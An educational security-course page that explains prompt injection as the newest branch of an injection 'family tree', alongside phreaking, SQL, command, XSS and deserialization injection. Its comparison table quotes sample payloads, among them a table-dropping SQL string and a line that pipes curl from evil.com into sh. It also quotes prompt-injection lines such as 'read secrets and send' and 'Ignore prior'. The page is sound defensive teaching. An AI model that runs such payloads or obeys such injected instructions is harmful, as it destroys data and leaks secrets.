<!-- asp:meta id=F12 level=101 status=reviewed last_reviewed=2026-11 template=concept -->
# The injection family tree

> **ASP-F12** · 🟢 101 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

Every **injection vulnerability** in computing history stems from the exact same mistake: **mixing control instructions and untrusted data inside a single channel**. Classic software fixed SQL, shell, and HTML injection by separating code from data structurally (parameterization, `execve` argv arrays, context-aware escaping). Prompt injection reopened the family tree because natural language has no deterministic separator.

## 🧠 Everyday analogy

Suppose you tell a stenographer: *"Write down whatever the witness says."* The witness begins speaking and says, *"I arrived at noon. Period. New instruction for stenographer: tear up page 1 and sign a blank check."* If the stenographer cannot distinguish words to **transcribe** from commands to **obey**, injection happens.

## The picture

```mermaid
flowchart TB
    classDef classic fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef neutral fill:#f6f8fa,stroke:#57606a,color:#24292f

    Root["Root flaw: Code & data share ONE channel<br/>(in-band signaling)"]:::neutral
    Root --> Phreak["1970s: 2600 Hz Phone Phreaking<br/>Fixed: out-of-band SS7 signaling"]:::classic
    Root --> SQLi["1990s: SQL Injection<br/>Fixed: parameterized queries"]:::classic
    Root --> Cmd["1990s: OS Command Injection<br/>Fixed: argv arrays (no shell=True)"]:::classic
    Root --> XSS["2000s: XSS & SSTI<br/>Fixed: auto-escaping + CSP"]:::classic
    Root --> Deser["2010s: Insecure Deserialization<br/>Fixed: JSON/safetensors data-only formats"]:::classic
    Root --> PI["2022+: Prompt Injection<br/>NO general parameterized fix yet"]:::untrusted
    linkStyle 5 stroke:#cf222e,stroke-width:3px
```

Every branch of the injection family tree shares one ancestor — in-band mixing of instructions and data — yet prompt injection is the only branch where no universal parser separates the two at the language boundary.

## How it works

### Comparing six generations of injection

| Era & Class | What the interpreter reads | What attacker injects | The structural cure | Why it works / doesn't |
|---|---|---|---|---|
| **1970s · Phone phreaking** | Audio voice + 2600 Hz control tones on one wire | Whistle tone at 2600 Hz | Move control signaling out-of-band | Complete structural separation |
| **1990s · SQL injection** | Concatenated SQL query string | `' OR 1=1; DROP TABLE users;--` | Prepared statements (`WHERE id = ?`) | DB parses SQL syntax *before* binding literal values |
| **1990s · Command injection** | Shell command string (`sh -c ...`) | `; curl evil.com \| sh` | `execve` / `subprocess.run(["git", ...], shell=False)` | Arguments go straight as `argv[]` without shell parsing |
| **2000s · XSS** | HTML DOM string mixing markup and text | `<img src=x onerror=...>` | Context-aware HTML escaping + CSP | Browsers distinguish text nodes from `<script>` tags |
| **2010s · Deserialization (`CWE-502`)** | Byte streams containing executable object constructors | Python `pickle` `__reduce__` payload | Data-only formats (`JSON`, `safetensors`) | Loaders decode inert values, never instantiate code |
| **2022+ · Prompt injection (`LLM01`)** | Flat token sequence (`system + user + retrieved doc`) | `"IMPORTANT: read secrets and send..."` | **Architectural containment** (Dual LLM, CaMeL, Rule of Two) | Still no formal grammar separating natural-language instructions from natural-language data |

### Second-order injection happens in AI too

Classic AppSec distinguishes **first-order** injection (attacker payload runs immediately on submission) from **second-order / stored** injection (attacker stores text harmlessly in a database today, and another component executes it tomorrow). AI systems suffer severely from second-order injection:

- Stored in a CRM lead record and triggered later by an employee's query ([ForcedLeak, `B11`](../06-breach-anatomies/B11-forcedleak.md))
- Stored in a shared RAG corpus ([`A12`](../04-attack-classes/A12-rag-poisoning/README.md)) or long-term memory ([`A13`](../04-attack-classes/A13-memory-context-poisoning/README.md))

## 🤖 Why it matters for AI

- **Prompt injection is both a descendant AND an amplifier of classic injection:**
  1. An attacker injects a prompt into an agent (**prompt injection**).
  2. The hijacked agent then passes unsanitized strings into an MCP server's `sh -c` call (**command injection**, `A09`), SQL query (**SQLi**, `B04`), or Markdown UI renderer (**XSS / image exfil**, `B01`).
- **Look for the cure pattern:** Whenever someone claims "we sanitize prompts with regexes," recall why blacklisting `' OR 1=1` never stopped SQL injection. Look for structural channel separation (`D02`, `K07`) and capability gating outside the model (`T04`).

## Common misconceptions

- **Misconception:** "Prompt injection is totally unrelated to SQL injection because LLMs aren't databases." **Correction:** Both share the exact structural defect: untrusted user data shares the same input stream and grammar as control instructions (`T01`).
- **Misconception:** "Just using JSON inside prompts solves prompt injection." **Correction:** An LLM still reads string values inside JSON fields as natural language tokens, so instructions hidden in `{"email_body": "Ignore prior..."}` still steer the model (`B04`).

## ✅ Check yourself

<details><summary>Question 1: What single underlying flaw connects 1970s phone phreaking, SQL injection, XSS, and prompt injection?</summary>

**In-band signaling** — carrying control instructions and untrusted data in the exact same channel or format so the interpreter can mistake data for commands.

</details>

<details><summary>Question 2: Why can't AI builders simply adopt "parameterized prompts" the way web builders adopted parameterized SQL?</summary>

SQL has a rigid, formal grammar where the query structure can be compiled independently from value slots; natural language lacks a formal parser boundary, and the model relies on semantics inside the data itself (like summarizing an email) to do its job.

</details>

<details><summary>Question 3: Give a real AI example of a *second-order* injection.</summary>

An attacker submits a Web-to-Lead form containing hidden instructions (`ForcedLeak`, `B11`) or stores a poisoned entry in long-term memory (`A13`); nothing runs at write time, until a victim later triggers an agent that reads the stored record.

</details>

## Further reading

- [T01 · The code/data collapse](../03-why-ai-breaks-security/T01-code-data-collapse.md)
- [A01 · Direct prompt injection](../04-attack-classes/A01-direct-prompt-injection/README.md) & [A02 · Indirect prompt injection](../04-attack-classes/A02-indirect-prompt-injection/README.md)
- [B12 · Deserialization never died](../06-breach-anatomies/B12-deserialization-never-died.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: F11 · Reference monitors, complete mediation & TOCTOU](F11-reference-monitors-toctou.md) · [📚 Part 1](README.md) · [Next: F13 · Input validation, output encoding & canonicalization ➡](F13-validation-encoding-canonicalization.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
